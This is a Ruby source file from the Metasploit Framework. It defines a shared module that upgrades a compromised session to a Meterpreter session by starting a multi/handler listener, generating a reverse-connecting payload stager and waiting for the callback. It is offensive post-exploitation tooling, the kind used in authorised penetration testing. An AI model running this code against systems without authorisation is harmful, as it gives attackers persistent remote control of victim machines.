# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

#
# Shared orchestration logic for session upgrade modules. Provides LHOST
# resolution, handler lifecycle, payload generation, and wait-for-session
# polling. Consuming modules implement `execute_upgrade` for delivery.
#
module Msf::Post::SessionUpgrade
  prepend Msf::Exploit::Remote::AutoCheck
  include Msf::Exploit::Retry

  def initialize(info = {})
    super

    register_options(
      [
        Msf::OptAddressLocal.new('LHOST', [false, 'IP of host that will receive the connection from the payload.']),
        Msf::OptInt.new('LPORT', [true, 'Port for payload to connect to.', 4444]),
        Msf::OptBool.new('HANDLER', [true, 'Start an exploit/multi/handler to receive the connection.', true])
      ]
    )

    register_advanced_options(
      [
        Msf::OptInt.new('HANDLE_TIMEOUT', [true, 'How long to wait (in seconds) for the session to come back.', 30])
      ]
    )
  end

  # Orchestration entry point. Consuming modules call this from `run`.
  def run_upgrade
    lhost = resolve_lhost
    if lhost.nil?
      fail_with(Msf::Exploit::Failure::BadConfig, 'Unable to determine LHOST. Please set LHOST manually.')
    end

    existing_session_ids = framework.sessions.keys.map(&:to_i).to_set

    start_upgrade_handler(lhost) if datastore['HANDLER']

    execute_upgrade(lhost)

    if datastore['HANDLER']
      wait_for_upgrade_session(existing_session_ids)
    end
  ensure
    cleanup_upgrade_handler
  end

  # Contract method — consuming modules must override this to deliver the
  # payload to the target. Raises NotImplementedError if not implemented.
  def execute_upgrade(lhost)
    raise NotImplementedError, 'Consuming modules must implement execute_upgrade(lhost)'
  end

  # Generates raw stager bytes via the framework payload API.
  #
  # @param lhost [String] the listen host for the payload
  # @param lport [Integer, String] the listen port for the payload
  # @param payload_name [String] framework payload name (e.g. 'windows/meterpreter/reverse_tcp')
  # @return [String, nil] raw payload bytes on success, nil on failure
  def generate_upgrade_payload(lhost, lport, payload_name)
    payload_obj = framework.payloads.create(payload_name)
    unless payload_obj
      print_error("Invalid payload: #{payload_name}")
      return nil
    end

    unless payload_obj.respond_to?(:generate_simple)
      print_error("Payload #{payload_name} does not support generate_simple")
      return nil
    end

    payload_obj.generate_simple('OptionStr' => "LHOST=#{lhost} LPORT=#{lport}")
  end

  # Msf::Simple::Post.run_simple validates the module before it runs, and that stores every option value in the
  # datastore, which makes an unset LPORT look user defined. Record whether the user chose LPORT before that happens.
  def validate
    if @lport_user_set.nil?
      @lport_user_set = !datastore.default?('LPORT')
      @lport_set_locally = datastore.user_defined.key?('LPORT')
    end
    super
  end

  private

  # Resolves the listener address using a three-source fallback:
  # module datastore > framework datastore > session tunnel_local.
  def resolve_lhost
    if datastore['LHOST'].present?
      return datastore['LHOST']
    end

    if framework.datastore['LHOST'].present?
      return framework.datastore['LHOST']
    end

    tunnel = session.tunnel_local
    if tunnel.present?
      if tunnel.include?('Local Pipe')
        print_error('Cannot determine LHOST from session. Please set LHOST manually.')
        return nil
      end

      host = tunnel.split(':').first
      if host.blank?
        print_error('Cannot determine LHOST from session. Please set LHOST manually.')
        return nil
      end

      return host
    end

    print_error('Unable to determine LHOST. Please set LHOST manually.')
    nil
  end

  # Checks whether a multi/handler is already listening on the given address and port.
  def check_for_listener(lhost, lport)
    framework.jobs.each_value do |j|
      next unless j.name =~ %r{multi/handler}

      job_lhost = j.ctx[0].datastore['LHOST']
      job_lport = j.ctx[0].datastore['LPORT']
      if lhost == job_lhost && lport == job_lport.to_i
        return true
      end
    end
    false
  end

  # True when the user did not choose LPORT, so the default may be replaced by a free port. A port the user set
  # explicitly is never changed, because a silent change would make a failure harder to troubleshoot.
  def automatic_lport?
    return datastore.default?('LPORT') if @lport_user_set.nil?

    !@lport_user_set
  end

  # True when the handler would bind a fixed port because ReverseListenerBindPort is set. The handler is created
  # from the framework, so it sees the global datastore and not the datastore of this module. A fixed bind port
  # also means the operating system is never asked for a free port, so the port 0 fallback cannot work.
  def fixed_bind_port?
    framework.datastore['ReverseListenerBindPort'].to_i > 0
  end

  # Starts an exploit/multi/handler as a background job to receive the upgraded session.
  #
  # When LPORT was not set by the user and the default port is taken, the handler is started on port 0 so the
  # operating system assigns a free port. LPORT is then updated to the port that is really listening.
  def start_upgrade_handler(lhost)
    lport = datastore['LPORT']

    if check_for_listener(lhost, lport)
      unless automatic_lport?
        fail_with(Msf::Exploit::Failure::BadConfig, "Port #{lport} is already in use by another handler.")
      end

      if fixed_bind_port?
        fail_with(Msf::Exploit::Failure::BadConfig, "Port #{lport} is already in use by another handler. ReverseListenerBindPort is set, so a free port cannot be chosen automatically.")
      end

      print_status("Port #{lport} is already in use by another handler, asking the operating system for a free port")
      lport = 0
    end

    job_id = launch_upgrade_handler(lhost, lport)
    if job_id.nil? && automatic_lport? && lport != 0 && !fixed_bind_port?
      print_status("Port #{lport} is not available, asking the operating system for a free port")
      lport = 0
      job_id = launch_upgrade_handler(lhost, lport)
    end

    if job_id.nil?
      where = lport == 0 ? 'a port assigned by the operating system' : "port #{lport}"
      fail_with(Msf::Exploit::Failure::Unknown, "Handler failed to start on #{where}. Check the handler output above.")
    end

    @upgrade_handler_job_id = job_id
    adopt_upgrade_handler_port(lhost, job_id) if lport == 0
    job_id
  end

  # Starts the handler job on the given port. This waits 2 seconds for the handler to bind, so the fallback to
  # port 0 after a failed first attempt takes about 4 seconds in total.
  #
  # @return [String, nil] the job ID, or nil if the handler job is gone after it had time to bind
  def launch_upgrade_handler(lhost, lport)
    payload_name = datastore['PAYLOAD']
    print_status("Starting exploit/multi/handler on #{lhost}:#{lport}") unless lport == 0

    handler_mod = framework.exploits.create('multi/handler')
    handler_mod.datastore['PAYLOAD'] = payload_name
    handler_mod.datastore['LHOST'] = lhost
    handler_mod.datastore['LPORT'] = lport
    handler_mod.datastore['ExitOnSession'] = true

    # An interrupt that arrives while the job is being created is held back until the job ID is recorded, so the
    # cleanup in run_upgrade can always stop the job that was started.
    job_id = nil
    Thread.handle_interrupt(Interrupt => :never) do
      handler_mod.exploit_simple({
        'Payload' => payload_name,
        'LocalInput' => user_input,
        'LocalOutput' => user_output,
        'RunAsJob' => true
      })
      job_id = handler_mod.job_id.to_s
      @upgrade_handler_job_id = job_id unless job_id.empty?
    end

    # Allow handler time to bind; if it fails, the job disappears
    Rex::ThreadSafe.sleep(2)
    if framework.jobs[job_id].nil?
      @upgrade_handler_job_id = nil
      return nil
    end

    job_id
  end

  # Reads the port the operating system assigned to the handler and stores it in LPORT, so that the payload
  # that is generated next connects to the listening port.
  def adopt_upgrade_handler_port(lhost, job_id)
    assigned_port = poll_until_truthy(timeout: 5) do
      # The job context starts with [exploit, payload, ...], as in check_for_listener. The handler stores the port
      # it bound on the payload, which is the second item. The exploit module that was passed to exploit_simple is
      # not changed, because the job runs on copies of it.
      port = framework.jobs[job_id]&.ctx&.[](1)&.datastore&.[]('LPORT').to_i
      port if port > 0
    end

    unless assigned_port
      fail_with(Msf::Exploit::Failure::Unknown, 'The handler is running but its assigned port is unknown. Set LPORT manually.')
    end

    # Record how to undo the change before it is made, so an interrupt between the two steps still restores LPORT.
    # The run validation stores the default LPORT in the datastore, so a stored value only counts as one the user set
    # when automatic_lport? says so.
    @upgrade_lport_original = { value: datastore['LPORT'], local: datastore.user_defined.key?('LPORT') && !automatic_lport? && @lport_set_locally != false }
    @upgrade_lport_adopted = true
    datastore['LPORT'] = assigned_port
    print_status("Using port #{assigned_port} assigned by the operating system for the handler on #{lhost}")
  end

  # Polls framework.sessions for a new session ID not in the existing set.
  def wait_for_upgrade_session(existing_session_ids)
    timeout = datastore['HANDLE_TIMEOUT']
    print_status("Waiting up to #{timeout} seconds for Meterpreter session...")

    new_session = poll_until_truthy(timeout: timeout) do
      new_ids = framework.sessions.keys.map(&:to_i).to_set - existing_session_ids
      new_ids.first unless new_ids.empty?
    end

    if new_session
      print_good('Meterpreter session opened successfully!')
      true
    else
      print_error("No session received within #{timeout} seconds. Increase HANDLE_TIMEOUT to wait longer")
      false
    end
  end

  # Stops the background handler job and clears the tracking state.
  # An LPORT that was chosen by the operating system is cleared again, so the next run starts from the default
  # and is not treated as a port the user set. A value set on this module, including an explicit 0, is put back. A value that comes from the global datastore
  # is left to that lookup.
  def cleanup_upgrade_handler
    if @upgrade_lport_adopted
      original = @upgrade_lport_original
      original[:local] ? datastore['LPORT'] = original[:value] : datastore.unset('LPORT')
      @upgrade_lport_adopted = false
    end

    return unless @upgrade_handler_job_id

    if framework.jobs[@upgrade_handler_job_id]
      framework.jobs.stop_job(@upgrade_handler_job_id)
    end
    @upgrade_handler_job_id = nil
  end
end
